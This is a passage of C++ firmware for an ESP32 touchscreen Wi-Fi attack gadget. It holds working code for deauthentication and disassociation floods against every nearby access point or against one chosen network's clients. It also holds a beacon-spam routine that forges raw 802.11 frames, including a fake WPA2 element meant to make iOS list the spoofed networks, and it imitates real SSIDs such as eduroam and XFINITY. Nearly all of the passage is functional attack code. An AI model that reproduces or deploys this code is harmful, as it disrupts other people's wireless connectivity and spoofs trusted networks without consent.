                     int *protectedOut = nullptr, UI *ui = nullptr,
                     bool *cancelled = nullptr, DNSServer *dns = nullptr,
                     WebServer *srv = nullptr,
                     std::function<void()> *svc = nullptr) {
  (void)ui;
  if (protectedOut) *protectedOut = 0;
  static ClientInfo snap[80];   // single-threaded: keep ~2 KB off the loop stack
  int n = copyClients(snap, 80);
  uint32_t sent = 0;
  int protectedCount = 0;
  static int cursor = 0;
  if (n <= 0) { cursor = 0; return 0; }
  if (cursor >= n) cursor = 0;
  size_t base = (size_t)cursor;
  for (size_t k = 0; k < (size_t)n && sent < (uint32_t)budget; k++) {
    size_t i = (base + k) % (size_t)n;
    if (ap && memcmp(snap[i].ap, ap, 6) != 0) continue;
    // Re-poll the softAP station table before every victim burst: a clone
    // client that associated mid-kick must enter the protected set at once.
    wifi_sta_list_t stas;
    memset(&stas, 0, sizeof(stas));
    if (esp_wifi_ap_get_sta_list(&stas) != ESP_OK) {
      if (protectedOut) *protectedOut = protectedCount;
      return sent;
    }
    cacheJoined(stas);
    if (isJoined(snap[i].mac) || isGuardProtected(snap[i].mac) ||
        millis() - snap[i].first < 100) {
      protectedCount++;                    // never kick our own guest / a join
      continue;
    }
    // Service touch/BOOT every ~2 frames so the 50 ms touch latch and the
    // on-screen STOP stay alive during a kick burst.
    if (svc && *svc) (*svc)();
    if (cancelled && *cancelled) return sent;
    sendDeauthBurst(snap[i].mac, snap[i].ap, 0, seq);
    sent++;
    cursor = (int)((i + 1) % (size_t)n);
    // Never starve DNS/HTTP or input across a multi-victim kick burst.
    if (dns) dns->processNextRequest();
    if (svc && *svc) (*svc)();
    if (cancelled && *cancelled) return sent;
    if (srv) srv->handleClient();
    if (svc && *svc) (*svc)();
    if (cancelled && *cancelled) return sent;
    yield();
  }
  if (protectedOut) *protectedOut = protectedCount;
  return sent;
}

// Broadcast sweep over every learned AP, one channel at a time. The radio
// needs a moment to settle after a channel change, so a tight per-channel
// burst beats retuning for every frame.
uint32_t kickSweep(uint16_t &seq, uint32_t &sweeps, UI *ui = nullptr,
                   bool *cancelled = nullptr) {
  static ApEntry snap[MAX_APS];
  int n;
  portENTER_CRITICAL(&gApMux);
  n = gApCount;
  memcpy(snap, gAps, sizeof(ApEntry) * n);
  portEXIT_CRITICAL(&gApMux);

  static const uint8_t bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  static const uint8_t reason = 0x07;
  uint32_t sent = 0;

  uint8_t hopMax = hopMaxChannel();
  for (uint8_t ch = 1; ch <= hopMax; ch++) {
    bool tuned = false;
    for (int i = 0; i < n; i++) {
      if (digitalRead(0) == LOW || (ui && ui->exitRequested(true))) {
        if (cancelled) *cancelled = true;
        return sent;
      }
      if (snap[i].ch != ch) continue;
      if (!tuned) {
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        gSniffCh = ch;
        delayMicroseconds(4000);
        tuned = true;
      }
      uint8_t de[26] = {0xC0, 0x00};
      memcpy(de + 4, bcast, 6);
      memcpy(de + 10, snap[i].bssid, 6);
      memcpy(de + 16, snap[i].bssid, 6);
      uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
      de[22] = (uint8_t)(sc & 0xFF);
      de[23] = (uint8_t)(sc >> 8);
      de[24] = reason;
      if (rawTx(de, sizeof(de))) sent++;
      de[0] = 0xA0;                  // disassoc, same addresses
      de[24] = 8;                    // disassoc reason 8 (leaving BSS)
      sc = (uint16_t)((seq++ & 0x0FFF) << 4);
      de[22] = (uint8_t)(sc & 0xFF);
      de[23] = (uint8_t)(sc >> 8);
      if (rawTx(de, sizeof(de))) sent++;
      if ((sent & 15) == 0) yield();
    }
  }
  sweeps++;
  return sent;
}

void deauthAll(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  carrierAp();
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
  gTxOk = 0;
  gTxFail = 0;

  auto drawStatic = [&]() {
    t.fillScreen(C_BG);
    ui.header("DEAUTH FLOOD", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("sniffing clients, hopping 1-13", 12, 44, 1);
    t.drawString("BOOT / TAP = STOP", 12, 58, 1);
  };
  drawStatic();

  gApCount = 0;
  startClientSniff(false, nullptr, 1);

  uint16_t seq = 0;
  uint32_t frames = 0;
  uint32_t lastAtk = 0;
  uint32_t lastSweep = 0;
  uint32_t sweeps = 0;
  uint32_t lastHop = millis();
  uint8_t hop = 1;
  uint8_t hopMax = hopMaxChannel();
  int peak = 0;

  bool cancelled = false;
  ui.waitRelease(60);  // drop any stale touch latch before arming STOP
  while (digitalRead(0) == HIGH && !cancelled) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      drawStatic();
      lastAtk = 0;
      continue;
    }
    // Any touch on the status screen stops the flood; the header X also
    // works, and BOOT exits. Keeping only the header meant the footer's
    // "TAP = STOP" did nothing.
    if (!asleep) {
      if (ui.exitRequested(true)) { cancelled = true; break; }
      if (ui.touch().pressed()) {
        ui.waitRelease(250);
        break;
      }
    }

    if (millis() - lastHop > 150) {
      lastHop = millis();
      hop = (hop >= hopMax) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
      gSniffCh = hop;
    }

    // Throttle the all-channel sweep so the sniffer gets real dwell time on
    // the hop channel between passes instead of being retuned every 12 ms.
    if (millis() - lastSweep > 90) {
      lastSweep = millis();
      frames += kickSweep(seq, sweeps, asleep ? nullptr : &ui, &cancelled);
      if (cancelled) break;
      gSniffCh = hop;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }

    if (millis() - lastAtk > 240) {
      lastAtk = millis();
      frames += deauthClients(seq, asleep ? nullptr : &ui, &cancelled) *
                kDeauthFramesPerBurst;
      if (cancelled) break;
      int n = currentClientCount();
      if (n > peak) peak = n;

      // The attack sweep retunes the radio; park it back on the sniff hop.
      gSniffCh = hop;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);

      if (!asleep) {
        t.fillRect(0, 78, W, 96, C_BG);
        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_GREEN, C_BG);
        char buf[40];
        snprintf(buf, sizeof(buf), "clients: %d", n);
        t.drawString(buf, 12, 82, 2);
        t.setTextColor(C_AMBER, C_BG);
        snprintf(buf, sizeof(buf), "kicks: %lu", (unsigned long)frames);
        t.drawString(buf, 12, 108, 2);
        t.setTextColor(C_MUTED, C_BG);
        snprintf(buf, sizeof(buf), "ch %d  aps %d  peak %d", hop,
                 (int)gApCount, peak);
        t.drawString(buf, 12, 136, 1);
        t.setTextColor(gTxFail > gTxOk ? C_AMBER : C_GREEN, C_BG);
        snprintf(buf, sizeof(buf), "tx %lu ok  %lu fail", (unsigned long)gTxOk,
                 (unsigned long)gTxFail);
        t.drawString(buf, 12, 152, 1);
        if (n == 0) {
          t.setTextColor(C_AMBER, C_BG);
          t.drawString("listening for traffic...", 12, 166, 1);
        }
      }
    }
    delay(4);
  }

  stopClientSniff();
  ui.waitRelease(400);
  waitBootRelease(1500);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  while (ssActive(ui)) {}
  (void)ssJustWoke(ui);

  auto drawDone = [&]() {
    t.fillScreen(C_BG);
    ui.header("DEAUTH FLOOD", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_AMBER, C_BG);
    char done[48];
    snprintf(done, sizeof(done), "%lu kicks, %d clients",
             (unsigned long)frames, peak);
    t.drawString(done, 12, 70, 2);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("tap to return", 12, 104, 1);
    ui.footer("TAP = BACK");
  };
  drawDone();
  int x, y;
  ssWaitTapDraw(ui, x, y, true, drawDone);
  ui.waitRelease(400);
}

}  // namespace

namespace wifi_tests {

void wifiSetProbeLearning(bool on) { setProbeLearning(on); }
bool sniffGuardProtected(const uint8_t *mac) { return isGuardProtected(mac); }

void openConnect(UI &ui) {
  ui.screensaverReset();
  Net nets[24];
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  t.fillScreen(C_BG);
  ui.header("OPEN WIFI", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("Scanning for open networks...", 12, 48, 2);

  int total = scanNets(nets, 24, &ui);
  if (total < 0) return;
  Net open[24];
  int m = 0;
  for (int i = 0; i < total; i++) {
    if (nets[i].open && !nets[i].hidden) open[m++] = nets[i];
  }

  if (m == 0) {
    auto drawEmpty = [&]() {
      t.fillScreen(C_BG);
      ui.header("OPEN WIFI", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("No open networks in range.", 12, 60, 2);
      ui.footer("BOOT = BACK");
    };
    drawEmpty();
    int x, y;
    ssWaitTapDraw(ui, x, y, true, drawEmpty);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  int sel = selectNetwork(ui, open, m, "OPEN WIFI");
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  String ssid = open[sel].ssid;
  uint8_t ch = open[sel].ch;
  uint8_t bssid[6];
  memcpy(bssid, open[sel].bssid, 6);

  auto drawConnecting = [&]() {
    t.fillScreen(C_BG);
    ui.header("OPEN WIFI", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString("fast connecting...", 12, 52, 2);
    t.setTextColor(C_TEXT, C_BG);
    char sbuf[40];
    ui.textFit(ssid.c_str(), sbuf, sizeof(sbuf), W - 24, 2);
    t.drawString(sbuf, 12, 84, 2);
  };
  drawConnecting();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false, true);
  delay(80);
  // BSSID + channel skips the full scan, so open APs are a one-second hop.
  WiFi.begin(ssid.c_str(), nullptr, ch, bssid);

  bool connected = false;
  bool cancelled = false;
  uint32_t waitStart = millis();
  uint32_t slept = 0;
  for (;;) {
    uint32_t t0 = millis();
    if (ssActive(ui, 10)) {
      slept += millis() - t0;
      continue;
    }
    if (ssJustWoke(ui)) {
      drawConnecting();
      continue;
    }
    if (WiFi.status() == WL_CONNECTED) {
      connected = true;
      break;
    }
    if (millis() - waitStart - slept >= 6000) break;
    if (digitalRead(0) == LOW || ui.exitRequested(true) ||
        ui.touch().pressed()) {
      ui.waitRelease(400);
      cancelled = true;
      break;
    }
    delay(100);
  }

  auto drawResult = [&]() {
    t.fillScreen(C_BG);
    ui.header("OPEN WIFI", true);
    t.setTextDatum(TL_DATUM);

    if (connected) {
      WiFi.setSleep(true);
      t.setTextColor(C_GOOD, C_BG);
      t.drawString("CONNECTED", 12, 48, 4);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("IP", 12, 90, 1);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString(WiFi.localIP().toString(), 12, 102, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("signal", 12, 130, 1);
      t.setTextColor(C_AMBER, C_BG);
      char rbuf[20];
      snprintf(rbuf, sizeof(rbuf), "%d dBm", WiFi.RSSI());
      t.drawString(rbuf, 12, 142, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("tap to disconnect", 12, 180, 1);
    } else if (cancelled) {
      t.setTextColor(C_AMBER, C_BG);
      t.drawString("STOPPED", 12, 48, 4);
    } else {
      t.setTextColor(C_BAD, C_BG);
      t.drawString("CONNECT FAILED", 12, 48, 3);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("network may have a captive portal", 12, 90, 1);
    }

    ui.footer("TAP = BACK");
  };
  drawResult();
  int x, y;
  ssWaitTapDraw(ui, x, y, true, drawResult);
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.disconnect(true);
  WiFi.mode(WIFI_OFF);
}

void deauth(UI &ui) {
  ui.screensaverReset();
  static const char *modes[] = {"DEAUTH FLOOD", "TARGET DEAUTH"};
  int mode = ui.menu("WIFI ATKS", modes, 2, true);
  if (mode < 0) return;
  if (mode == 0) {
    deauthAll(ui);
    return;
  }

  Net nets[32];
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  t.fillScreen(C_BG);
  ui.header("TARGET DEAUTH", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("Scanning 2.4 GHz...", 12, 48, 2);

  int n = scanNets(nets, 32, &ui);
  if (n < 0) return;
  if (n == 0) {
    auto drawNone = [&]() {
      t.fillScreen(C_BG);
      ui.header("TARGET DEAUTH", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("No networks found.", 12, 60, 2);
      ui.footer("BOOT = BACK");
    };
    drawNone();
    int x, y;
    ssWaitTapDraw(ui, x, y, true, drawNone);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  int sel = selectNetwork(ui, nets, n, "DEAUTH TARGET");
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  Net &target = nets[sel];
  drawTestFrame(ui, "DEAUTH", target.ssid, target.ch);

  t.setTextColor(C_MUTED, C_BG);
  t.drawString("BOOT / TAP = STOP", 12, 104, 1);

  carrierAp();
  esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
  setProbeLearning(false);
  startClientSniff(true, target.bssid, target.ch);

  uint16_t seq = 0;
  uint32_t kicks = 0;
  uint32_t lastDraw = 0;
  uint32_t lastAtk = 0;
  int lastN = 0;

  uint8_t bcast[26] = {0xC0, 0x00, 0x00, 0x00,
                       0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(bcast + 10, target.bssid, 6);
  memcpy(bcast + 16, target.bssid, 6);
  bcast[24] = 0x07;
  bcast[25] = 0x00;

  int clientCursor = 0;
  bool stop = false;
  auto drawStatic = [&]() {
    drawTestFrame(ui, "DEAUTH", target.ssid, target.ch);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("BOOT / TAP = STOP", 12, 104, 1);
  };
  ui.waitRelease(60);  // drop any stale touch latch before arming STOP
  while (digitalRead(0) == HIGH && !stop) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      drawStatic();
      lastDraw = 0;
      continue;
    }
    if (!asleep) {
      if (ui.exitRequested(true)) { stop = true; break; }
      if (ui.touch().pressed()) {
        ui.waitRelease(400);
        stop = true;
        break;
      }
    }

    if (millis() - lastAtk > 110) {
      lastAtk = millis();
      ClientInfo snap[80];
      int n = copyClients(snap, 80);
      lastN = n;
      if (n > 0) {
        esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);
        gSniffCh = target.ch;
        // Bounded work per pass so BOOT/X stay responsive during bursts.
        if (clientCursor >= n) clientCursor = 0;
        for (int k = 0; k < 4; k++) {
          if (digitalRead(0) == LOW ||
              (!asleep && ui.exitRequested(true))) {
            stop = true;
            break;
          }
          int i = clientCursor;
          clientCursor = (clientCursor + 1) % n;
          sendDeauthBurst(snap[i].mac, snap[i].ap, 0, seq);
          kicks += kDeauthFramesPerBurst;
        }
        if (stop) break;
        yield();
      } else {
        clientCursor = 0;
        // No associated client seen yet. A broadcast frame with the real
        // BSSID as source is the only thing left; most stacks ignore it but
        // some cheap IoT radios still honour it.
        uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
        bcast[22] = (uint8_t)(sc & 0xFF);
        bcast[23] = (uint8_t)(sc >> 8);
        rawTx(bcast, sizeof(bcast));
      }
    }

    if (!asleep && millis() - lastDraw > 250) {
      lastDraw = millis();
      t.fillRect(0, 100, W, 92, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_GREEN, C_BG);
      char line[40];
      snprintf(line, sizeof(line), "clients: %d", lastN);
      t.drawString(line, 12, 102, 2);
      t.setTextColor(C_AMBER, C_BG);
      snprintf(line, sizeof(line), "kicks: %lu", (unsigned long)kicks);
      t.drawString(line, 12, 128, 2);
      t.setTextColor(C_MUTED, C_BG);
      if (lastN == 0) {
        t.drawString("waiting for a frame from a client", 12, 158, 1);
      } else {
        t.drawString("unicast deauth + disassoc", 12, 158, 1);
      }
    }

    delay(4);
  }

  stopClientSniff();
  setProbeLearning(true);
  ui.waitRelease(400);
  waitBootRelease(1500);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  while (ssActive(ui)) {}
  (void)ssJustWoke(ui);

  auto drawDone = [&]() {
    t.fillScreen(C_BG);
    ui.header("TARGET DEAUTH", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_AMBER, C_BG);
    char done[48];
    snprintf(done, sizeof(done), "%lu kicks, %d clients", (unsigned long)kicks, lastN);
    t.drawString(done, 12, 70, 2);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("tap to return", 12, 104, 1);
    ui.footer("TAP = BACK");
  };
  drawDone();
  int x, y;
  ssWaitTapDraw(ui, x, y, true, drawDone);
  ui.waitRelease(400);
}

void beaconTest(UI &ui) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  // Arabic-first. These are the beacon labels used by the attack; English is
  // the garnish. Each one is short enough for the 32-byte SSID IE, so the UTF-8
  // trim is only a safety net now.
  static const char *arabicNames[] = {
      "ماعندك نت شحاد",
      "شحاد",
      "ماعندك نت مسكين",
      "بحبك",
      "بوس ايدي عشان نت",
      "ماعندك نتو",
      "فقير بدون نت",
      "نت مجاني",
      "شبكة الشحادين",
      "ادفع اول",
      "ممنوع النت",
      "نت الفقراء",
      "خدلك نت",
      "بلا نت",
      "شبكة فقراء",
      "نت ببلاش",
      "اشترك ياحبيبي",
      "واي فاي مكسور",
      "شحاد نت",
      "ماعندك ولا نت",
      "نت ياحسرة",
      "قرفان من النت",
      "شبكة الحبايب",
      "نت الليل",
      "نام ياحبيبي",
      "مفيش نت",
      "النت عند الجيران",
      "اسأل عن نتك",
      "شبكة الرجالة",
      "نت مقطوع",
      "كلمني على النت",
      "خليها مستورة",
      "الله يعينك",
      "مافي نت",
      "نت الضحك",
      "شحادة نت",
      "بلا فايدة",
      "نت مستعمل",
      "خمسة جنيه نت",
      "مش شغال",
      "اشرب مية",
      "قاعد اتصفح",
  };
  const int arCount = sizeof(arabicNames) / sizeof(arabicNames[0]);

  static const char *englishNames[] = {
      "Free_WiFi",
      "FBI_SURVEILLANCE_VAN",
      "Pretty_Fly_For_A_WiFi",
      "Get_Your_Own_WiFi",
      "404_Network_Not_Found",
      "Tell_My_WiFi_I_Love_Her",
      "Dora_The_Explorer",
      "Skynet_Global",
      "Virus_Upload_Station",
      "Not_A_Bomb",
      "Loading_Please_Wait",
      "Router_IHateYou",
      "The_Internet",
      "Wu_Tang_LAN",
      "LAN_of_the_Dead",
      "Martin_Router_King",
      "Click_Here_For_Virus",
      "No_More_Mr_Nice_Guy",
      "Hide_Your_Kids",
      "CYDRA",
      "NSA_Free_WiFi",
      "IP_Freely",
      "Wake_Me_Up_Before_You_Go",
      "Free_WiFi_Trust_Me",
      "Definitely_Not_FBI",
      "Password_Is_Password",
      "Click_For_Free_Robux",
      "Your_Data_Is_Safe",
      "No_Cap_Free_WiFi",
      "Router_McRouterface",
      "Get_Off_My_LAN",
      "Buffering_Since_2004",
      "Loading_Your_Data",
      "Mom_Use_This_One",
      "Toilet_Cam_2.4G",
      "Nice_Try_FBI",
      "No_Internet_Just_Vibes",
      "Subscribe_For_WiFi",
      "One_Dollar_WiFi",
      "Totally_Legit_AP",
      "Hack_Me_If_You_Can",
      "WiFi_For_Rent",
      "No_Signal_No_Life",
      "Please_Connect_Me",
      "Totally_Not_A_Honeypot",
      "Free_WiFi_No_Catch",
      "Broken_Router_Club",
      "My_Neighbor_Sucks",
      "WiFi_Is_A_Myth",
      "Stop_Asking",
  };
  const int enCount = sizeof(englishNames) / sizeof(englishNames[0]);

  // Real-world SSIDs: neighbourhood routers, phone hotspots, cafes, hotels.
  static const char *realNames[] = {
      "Home", "Home_2.4G", "Home_5G", "NETGEAR", "NETGEAR-5G",
      "TP-Link_2.4G", "TP-Link_A7C2", "Linksys", "Fritz!Box 7490",
      "BT-Hub6", "BTWiFi-with-FON", "SkyBroadband", "Virgin Media",
      "EE-BrightBox-4d2", "TalkTalk1234", "AndroidAP", "AndroidAP_1a2b",
      "iPhone", "iPhone (2)", "eduroam", "Starbucks WiFi", "Hotel_Guest",
      "Office_5G", "ATT-WiFi", "XFINITY", "xfinitywifi", "FreeWiFi",
  };
  const int realCount = sizeof(realNames) / sizeof(realNames[0]);

  static const char *sets[] = {"ALL", "ARABIC ONLY", "ENGLISH ONLY",
                               "REALISTIC", "RANDOM MIX"};
  int setMode = ui.menu("NAME SET", sets, 5, true);
  if (setMode < 0) {
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  const char *setName = sets[setMode];
  gTxOk = 0;
  gTxFail = 0;

  // Raw beacons need an interface that owns the radio. A hidden carrier
  // softAP lets rawTx use WIFI_IF_AP; an unassociated STA-only interface
  // reports ESP_OK while silently dropping frames on this IDF.
  WiFi.mode(WIFI_AP);
  WiFi.softAP("_", nullptr, 6, 1, 1);
  delay(60);
  esp_wifi_set_ps(WIFI_PS_NONE);

  esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
  delay(2);  // post-tune settle before the first beacon

  auto drawStatic = [&]() {
    t.fillScreen(C_BG);
    ui.header("BEACON SPAM", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("BOOT / TAP = STOP", 12, 34, 1);
    t.drawString("SET", 12, 54, 1);
    t.setTextColor(C_TEXT, C_BG);
    char setBuf[40];
    ui.textFit(setName, setBuf, sizeof(setBuf), W - 56, 2);
    t.drawString(setBuf, 48, 52, 2);

    char counts[32];
    snprintf(counts, sizeof(counts), "AR %d EN %d R %d", arCount, enCount,
             realCount);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString(counts, W - 108, 34, 1);
    ui.footer("BOOT / TAP = STOP   CH 6/1/11");
  };
  drawStatic();

  bool stop = false;
  uint32_t count = 0;
  uint32_t beaconFrames = 0;
  uint32_t started = millis();
  uint32_t lastDraw = 0;
  uint8_t src[6] = {0x02, 0x00, 0x00, 0x00, 0x00, 0x00};
  uint8_t frame[128];
  int bch = 6;
  uint8_t hopIdx = 0;
  uint32_t lastHop = started;
  uint16_t bseq = 0;

  // 40-bit FNV-1a of the SSID fills BSSID bytes 1..5 (byte 0 stays 0x02,
  // locally administered unicast), so every unique SSID has one stable BSSID.
  auto ssidHash = [](const char *s) -> uint64_t {
    uint64_t h = 14695981039346656037ULL;
    while (*s) {
      h ^= (uint8_t)*s++;
      h *= 1099511628211ULL;
    }
    return h;
  };

  // iOS scans each channel ~180 ms per sweep and re-sweeps every ~10 s.
  // Mirror the tools that show up on iOS 26: park on channel 6/1/11 for
  // ~2.8 s each, repeat one stable 30-name set 3 copies per name (one pass
  // ~60-180 ms, continuously), WPA2-PSK-CCMP RSN IE, caps 0x0411, 100 TU.
  static const uint8_t kHopCh[3] = {6, 1, 11};
  const uint32_t kChannelDwellMs = 2800;
  const uint32_t kBeaconGapMs = 2;
  const int kVisMax = 30;
  const char *visSsid[kVisMax];
  const char *visTag[kVisMax];
  int visLabel[kVisMax];
  bool visAr[kVisMax];
  int visCount = 0;
  if (setMode != 4) {
    int wantAr = setMode == 1 ? arCount : (setMode == 0 ? 12 : 0);
    int wantEn = setMode == 2 ? enCount : (setMode == 0 ? 12 : 0);
    int wantRe = setMode == 3 ? realCount
               : (setMode == 0 ? (realCount < 6 ? realCount : 6) : 0);
    if (setMode == 1 && wantAr > kVisMax) wantAr = kVisMax;
    if (setMode == 2 && wantEn > kVisMax) wantEn = kVisMax;
    for (int i = 0; i < wantAr && visCount < kVisMax; i++) {
      visSsid[visCount] = arabicNames[i];
      visTag[visCount] = "ARABIC";
      visLabel[visCount] = i + 1;
      visAr[visCount] = true;
      visCount++;
    }
    for (int i = 0; i < wantEn && visCount < kVisMax; i++) {
      visSsid[visCount] = englishNames[i];
      visTag[visCount] = "ENGLISH";
      visLabel[visCount] = i + 101;
      visAr[visCount] = false;
      visCount++;
    }
    for (int i = 0; i < wantRe && visCount < kVisMax; i++) {
      visSsid[visCount] = realNames[i];
      visTag[visCount] = "REAL";
      visLabel[visCount] = i + 201;
      visAr[visCount] = false;
      visCount++;
    }
    if (visCount == 0) { visSsid[0] = "Free_WiFi"; visTag[0] = "REAL"; visLabel[0] = 1; visAr[0] = false; visCount = 1; }
  }

  while (digitalRead(0) == HIGH && !stop) {
    bool asleep = ssActive(ui);
    if (!asleep && ssJustWoke(ui)) {
      drawStatic();
      lastDraw = 0;
      continue;
    }
    if (!asleep) {
      if (ui.exitRequested(true)) { stop = true; break; }
      if (ui.touch().pressed()) {
        ui.waitRelease(400);
        stop = true;
        break;
      }
    }

    if (millis() - lastHop >= kChannelDwellMs) {
      lastHop = millis();
      hopIdx = (uint8_t)((hopIdx + 1) % 3);
      bch = kHopCh[hopIdx];
      esp_err_t ce = esp_wifi_set_channel(bch, WIFI_SECOND_CHAN_NONE);
      if (ce != ESP_OK) {
        bch = 6;
        hopIdx = 0;
        esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
      }
      delay(2);  // post-tune settle before first beacon on the new channel
    }
    int ch = bch;

    const char *ssid;
    const char *tag;
    int label;
    bool isArabic = false;
    static char mixBuf[36];
    if (setMode == 4) {
      // RANDOM MIX: new pool + entry each pass. Realistic names get a random
      // 2-digit suffix so the air never repeats one BSSID set.
      int pool = (int)(esp_random() % 3);
      int idx = 0;
      if (pool == 0) {
        idx = (int)(esp_random() % (uint32_t)arCount);
        ssid = arabicNames[idx];
        tag = "MIX-AR";
        label = idx + 301;
        isArabic = true;
      } else if (pool == 1) {
        idx = (int)(esp_random() % (uint32_t)enCount);
        ssid = englishNames[idx];
        tag = "MIX-EN";
        label = idx + 401;
      } else {
        idx = (int)(esp_random() % (uint32_t)realCount);
        snprintf(mixBuf, sizeof(mixBuf), "%.22s_%02u", realNames[idx],
                 (unsigned)(esp_random() % 100));
        ssid = mixBuf;
        tag = "MIX-RL";
        label = idx + 501;
      }
    } else {
      int vi = (int)(count % (uint32_t)visCount);
      ssid = visSsid[vi];
      tag = visTag[vi];
      label = visLabel[vi];
      isArabic = visAr[vi];
    }
    size_t slen = utf8Trim(ssid, 32);

    // Stable BSSID per unique SSID from its hash, no cross-pool collisions.
    uint64_t sh = ssidHash(ssid);
    src[0] = 0x02;  // locally administered, unicast
    src[1] = (uint8_t)(sh >> 32);
    src[2] = (uint8_t)(sh >> 24);
    src[3] = (uint8_t)(sh >> 16);
    src[4] = (uint8_t)(sh >> 8);
    src[5] = (uint8_t)sh;

    uint8_t *p = frame;
    *p++ = 0x80;                 // beacon
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x00;
    memset(p, 0xFF, 6);          // broadcast
    p += 6;
    memcpy(p, src, 6);           // source
    p += 6;
    memcpy(p, src, 6);           // BSSID
    p += 6;
    *p++ = 0x00;
    *p++ = 0x00;                 // sequence
    memset(p, 0x00, 8);          // timestamp
    p += 8;
    *p++ = 0x64;                 // beacon interval 100 TU
    *p++ = 0x00;
    *p++ = 0x11;                 // capability: ESS + privacy + short slot
    *p++ = 0x04;
    *p++ = 0x00;                 // SSID IE
    *p++ = (uint8_t)slen;
    memcpy(p, ssid, slen);
    p += slen;
    *p++ = 0x01;                 // rates IE
    *p++ = 0x08;
    *p++ = 0x82;
    *p++ = 0x84;
    *p++ = 0x8B;
    *p++ = 0x96;
    *p++ = 0x0C;
    *p++ = 0x12;
    *p++ = 0x18;
    *p++ = 0x24;
    *p++ = 0x03;                 // DS parameter IE
    *p++ = 0x01;
    *p++ = (uint8_t)ch;
    *p++ = 0x32;                 // extended rates (24/36/48/54M, no dupes)
    *p++ = 0x04;
    *p++ = 0x30;
    *p++ = 0x48;
    *p++ = 0x60;
    *p++ = 0x6C;
    *p++ = 0x05; *p++ = 0x04;    // TIM IE: DTIM count 0, period 1, no bitmap
    *p++ = 0x00; *p++ = 0x01; *p++ = 0x00; *p++ = 0x00;
    // RSN IE: WPA2-PSK / CCMP. Advertises a secured network so iOS 26 lists
    // it instead of filtering open spam beacons.
    *p++ = 0x30; *p++ = 0x14;    // RSN IE, length 20
    *p++ = 0x01; *p++ = 0x00;    // version 1
    *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x04;  // group CCMP
    *p++ = 0x01; *p++ = 0x00;    // pairwise count 1
    *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x04;  // pairwise CCMP
    *p++ = 0x01; *p++ = 0x00;    // AKM count 1
    *p++ = 0x00; *p++ = 0x0F; *p++ = 0xAC; *p++ = 0x02;  // PSK
    *p++ = 0x00; *p++ = 0x00;    // RSN capabilities

    int len = p - frame;
    count++;

    // Three copies per name 1-2 ms apart, full set every ~60-180 ms.
    for (int rep = 0; rep < 3 && !stop; rep++) {
      if (!asleep && (digitalRead(0) == LOW || ui.exitRequested(true))) {
        stop = true;
        break;
      }
      if (rep) delay(1);
      uint16_t sc = (uint16_t)((bseq++ & 0x0FFF) << 4);
      frame[22] = (uint8_t)(sc & 0xFF);
      frame[23] = (uint8_t)(sc >> 8);
      uint64_t ts = 1000000ULL + (uint64_t)(millis() - started) * 1000ULL;
      for (uint8_t b = 0; b < 8; b++) {
        frame[24 + b] = (uint8_t)(ts & 0xFF);
        ts >>= 8;
      }
      if (rawTx(frame, len)) beaconFrames++;
    }
